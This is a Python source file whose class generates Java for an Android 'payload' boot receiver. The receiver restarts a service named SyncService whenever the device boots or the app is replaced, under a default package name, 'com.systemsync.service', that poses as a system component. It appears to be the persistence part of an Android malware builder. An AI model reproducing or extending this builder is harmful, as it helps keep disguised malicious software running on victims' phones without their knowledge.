class BootJava:
    """Generate boot receiver java for android payload."""

    def generate(self, package_name="com.systemsync.service"):
        """Build the boot java."""
        boot_receiver_java = [
            f"package {package_name};",
            "import android.content.BroadcastReceiver;",
            "import android.content.Context;",
            "import android.content.Intent;",
            "import android.os.Build;",
            "public class BootReceiver extends BroadcastReceiver {",
            "    @Override",
            "    public void onReceive(Context context, Intent intent) {",
            "        String action = intent.getAction();",
            "        if (action == null) return;",
            "        boolean relevant = Intent.ACTION_BOOT_COMPLETED.equals(action)",
            "                || Intent.ACTION_MY_PACKAGE_REPLACED.equals(action);",
            "        if (!relevant) return;",
            "        Intent svc = new Intent(context, SyncService.class);",
            "        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {",
            "            context.startForegroundService(svc);",
            "        } else {",
            "            context.startService(svc);",
            "        }",
            "    }",
            "}",
        ]
        return "\n".join(boot_receiver_java)

    def __repr__(self) -> str:
        """Return a generic string representation of the instance."""
        return f"<{type(self).__name__} object at {hex(id(self))}>"
